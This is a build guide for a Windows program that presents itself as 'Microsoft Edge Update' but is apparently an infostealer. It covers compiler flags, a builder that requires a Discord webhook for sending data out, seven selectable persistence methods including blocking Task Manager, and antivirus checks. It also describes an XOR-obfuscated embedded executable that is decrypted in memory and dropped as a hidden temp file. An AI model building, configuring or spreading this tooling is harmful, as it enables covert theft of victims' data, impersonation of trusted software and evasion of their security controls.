# Build

## 1. Prerequisites

| Item | Version / Note |
|------|-----------------|
| Windows | 10/11 x64 (the code uses Win32 APIs and `windows.h`) |
| MSYS2 | https://www.msys2.org/ (or any UCRT MinGW-w64 toolchain) |
| Toolchain | `mingw-w64-ucrt-x86_64-gcc` package (UCRT64) |
| `windres` | included in the package above |
| PowerShell | no longer required at runtime (native copies are used) |

Installation in MSYS2:

```bash
pacman -Syu
pacman -S --needed mingw-w64-ucrt-x86_64-gcc make
```

Open the **MSYS2 UCRT64** terminal (not the default MSYS) and confirm:

```bash
g++ --version
windres --version
```

The paths expected by the `Makefile` are:

```
C:\msys64\ucrt64\bin\g++.exe
C:\msys64\ucrt64\bin\windres.exe
```

If the toolchain is installed elsewhere (for example WinLibs), override `CXX` and `RC`
on the command line or edit the `Makefile`.

---

## 2. Build via Makefile

```bash
make            # compiles and links
make clean      # removes .o files and the binary
```

Generated target: `bin/MicrosoftEdgeUpdate.exe` (GUI subsystem, `-mwindows`).

Flags used (`Makefile`):

```
CXXFLAGS = -Os -s -static -std=c++17 -fno-exceptions -fno-rtti -Wall -Wextra
           -Wno-cast-function-type -Wno-missing-field-initializers
LDFLAGS  = -mwindows -lwinhttp -lwininet -liphlpapi -lcrypt32 -lws2_32 -lshlwapi
           -lole32 -lgdi32 -lgdiplus -ladvapi32 -luser32 -static
```

`-s` strips symbols; `-static` avoids depending on MinGW DLLs on the target; `-mwindows`
selects the Windows subsystem so no console is created. `advapi32` is needed for the AV
service checks and `SeDebugPrivilege`; `user32` for window/DUI APIs.

### Setting persistence manually

The `Makefile` does not read the builder's options. To include persistence via make, add
`-D` flags to `CXXFLAGS`:

```bash
make CXXFLAGS="-Os -s -static -std=c++17 -fno-exceptions -fno-rtti -Wall -Wextra -DPERSIST_STARTUP -DPERSIST_REGUSER"
```

Available flags: `PERSIST_STARTUP`, `PERSIST_REGUSER`, `PERSIST_REGHKLM`,
`PERSIST_SYS32`, `PERSIST_SCHTASKS`, `PERSIST_CRITICAL`, `PERSIST_BLOCK_TASKMGR`.

Without defines, the binary makes no persistence changes.

---

## 3. Build via the builder (`build_tool.exe`)

The builder is a Windows console executable that:

1. Displays the ASCII art (`TEMPLATE/HOW THE ASCII ART SHOULD LOOK.txt`).
2. Detects `g++`/`windres` on PATH.
3. Requires the webhook (`--webhook` or prompt; there is **no default**) and asks for
   the persistence methods. An empty webhook aborts the build.
4. Generates `src/config.hpp`.
5. Compiles `windres` + the four `.cpp` files and links `bin\MicrosoftEdgeUpdate.exe`
   with `-mwindows`.

Interactive usage:

```bash
build_tool.exe
```

Command-line usage:

```bash
build_tool.exe --webhook "https://discord.com/api/webhooks/ID/TOKEN" --persist "1,2,5"
build_tool.exe --webhook "https://discord.com/api/webhooks/ID/TOKEN" --persist all
build_tool.exe --persist none
```

`--persist` accepts:
- `all`
- `none`
- a comma-separated list of keys `1..7`:

| Key | Define |
|-----|--------|
| 1 | `PERSIST_STARTUP` |
| 2 | `PERSIST_REGUSER` |
| 3 | `PERSIST_REGHKLM` |
| 4 | `PERSIST_SYS32` |
| 5 | `PERSIST_SCHTASKS` |
| 6 | `PERSIST_CRITICAL` |
| 7 | `PERSIST_BLOCK_TASKMGR` |

Output: `bin\MicrosoftEdgeUpdate.exe`.

### Rebuilding the builder

`build_tool.exe` is shipped ready to use. To rebuild it:

```bash
g++ -Os -s -static -std=c++17 -o build_tool.exe build_tool.cpp
```

---

## 4. Embedded resources

`src/resource.rc` references:

```rc
IDR_LEVATOR RCDATA "..\\chromelevator_x64.dat"
IDI_ICON1  ICON  "..\\edge.ico"
```

plus a `VERSIONINFO` block that presents the binary as `Microsoft Edge Update`
(`CompanyName=Microsoft Corporation`, `OriginalFilename=MicrosoftEdgeUpdate.exe`).

- `chromelevator_x64.dat` is the XOR-obfuscated copy of `chromelevator_x64.exe` (key
  `0xA7`, byte-wise). `extract_resource()` decrypts it in memory and writes a random
  hidden `%TEMP%\cl_<hex>.exe` at runtime. The original `.exe` stays in the repository as
  a reference; the build uses the `.dat` only.
- `windres` resolves `..\` relative to `src/resource.rc`, so `make` runs from the project
  root and the builder's `-i src\resource.rc` works from its own directory.
- To change the icon, replace `edge.ico` keeping the same name.
- To change the masqueraded metadata, edit the `VS_VERSION_INFO` block.

---

## 5. Troubleshooting

| Symptom | Likely cause | Fix |
|---------|--------------|-----|
| `windres: command not found` | Wrong MSYS terminal | Use **MSYS2 UCRT64** |
| `undefined reference to WinHttp*` | Missing `-lwinhttp` | Use the Makefile/builder |
| `undefined reference to OpenSCManagerW` / `AdjustTokenPrivileges` | Missing `-ladvapi32` | Use the Makefile/builder |
| `undefined reference to WinMain` | Link without `-mwindows` | Use the Makefile/builder |
| `fatal error: windows.h` | Non-UCRT toolchain | Install `mingw-w64-ucrt-x86_64-gcc` |
| `resource.rc: No such file` | Run from outside `src/` | Run `make` from the root |
| Huge binary | `-s`/`-static` missing | Keep the original flags |
| Chromelevator does not extract | Stale `.o`/`.res` or `.dat` missing | `make clean && make`; verify `chromelevator_x64.dat` |
| `undefined reference to Gdiplus*` | Missing `-lgdiplus` | Use the Makefile/builder |

---

## 6. Reproducibility

The repository includes the original build artifacts in `bin/` (final binary) and
`chromelevator_x64.exe` / `chromelevator_x64.dat`. The `.o` and `.res` files are excluded
via `.gitignore`; they are regenerated during compilation.

> The v3.0 reference binary was built on 2026-12-26 with MinGW-w64 UCRT (GCC 16.1.0).
> Different GCC versions may produce different hashes.
